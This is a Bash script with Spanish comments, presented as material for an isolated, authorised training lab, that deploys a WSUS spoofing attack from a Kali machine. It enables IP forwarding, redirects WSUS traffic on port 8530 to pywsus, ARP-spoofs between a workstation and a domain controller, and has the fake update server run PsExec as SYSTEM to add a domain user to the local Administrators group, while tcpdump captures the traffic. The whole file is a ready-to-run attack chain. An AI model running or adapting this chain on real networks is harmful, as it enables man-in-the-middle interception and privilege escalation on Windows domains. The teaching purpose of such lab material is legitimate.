#!/usr/bin/env bash
# deploy-kali.sh — Levanta la cadena de WSUS spoofing en el lado atacante (Kali).
# Lab VirtualBox AISLADO y AUTORIZADO. Material docente. No usar fuera de ese entorno.
# Hace: ip_forward=1 · iptables REDIRECT 8530 -> pywsus · pywsus (bajo pty) ·
#       tcpdump (evidencia) · arpspoof bidireccional WS01<->DC01.
# Requiere root (sudo) y haber corrido antes setup-pywsus-kali.sh.  Uso:  sudo ./deploy-kali.sh
set -euo pipefail

IFACE="${IFACE:-eth0}"
KALI_IP="${KALI_IP:-10.0.2.101}"
DC_IP="${DC_IP:-10.0.2.5}"
WS_IP="${WS_IP:-10.0.2.100}"
WSUS_PORT="${WSUS_PORT:-8530}"
PYWSUS_DIR="${PYWSUS_DIR:-/home/kali/lab-44/pywsus}"
PAYLOAD_EXE="${PAYLOAD_EXE:-PsExec64.exe}"
GROUP="${GROUP:-Administradores}"
TARGET_USER="${TARGET_USER:-CORP\\empleado1}"
OUTDIR="${OUTDIR:-/home/kali/wsus-lab/evidencias}"
PAYLOAD_ARGS="${PAYLOAD_ARGS:--accepteula -s cmd /c net localgroup ${GROUP} ${TARGET_USER} /add}"

[ "$(id -u)" -eq 0 ] || { echo "Ejecuta con sudo."; exit 1; }
mkdir -p "$OUTDIR"

sysctl -w net.ipv4.ip_forward=1 >/dev/null

iptables -t nat -C PREROUTING -i "$IFACE" -p tcp -d "$DC_IP" --dport "$WSUS_PORT" -j REDIRECT --to-ports "$WSUS_PORT" 2>/dev/null \
  || iptables -t nat -A PREROUTING -i "$IFACE" -p tcp -d "$DC_IP" --dport "$WSUS_PORT" -j REDIRECT --to-ports "$WSUS_PORT"

# pywsus usa termios/tty sobre stdin (teclas q/r) y PETA si no hay TTY -> se lanza bajo pseudo-TTY con script(1).
PYWSUS_USER="$(stat -c '%U' "$PYWSUS_DIR")"
RUN="cd '$PYWSUS_DIR' && exec venv/bin/python pywsus.py -H '$KALI_IP' -p '$WSUS_PORT' -e '$PAYLOAD_EXE' -c '$PAYLOAD_ARGS' -v --log-file '$PYWSUS_DIR/wsus.log'"
sudo -u "$PYWSUS_USER" bash -c "nohup script -qfc \"$RUN\" '$OUTDIR/pywsus.console' >/dev/null 2>&1 &"
sleep 1
ss -tlnp | grep ":$WSUS_PORT" || { echo "!! pywsus no esta escuchando"; exit 1; }

nohup tcpdump -i "$IFACE" -n -s0 -w "$OUTDIR/wsus-capture.pcap" "arp or tcp port $WSUS_PORT" >/dev/null 2>"$OUTDIR/tcpdump.stderr" &
nohup arpspoof -i "$IFACE" -t "$WS_IP" -r "$DC_IP" >/dev/null 2>&1 &

echo "[+] Cadena levantada. pywsus en ${KALI_IP}:${WSUS_PORT}. Teardown: sudo ./teardown-kali.sh"
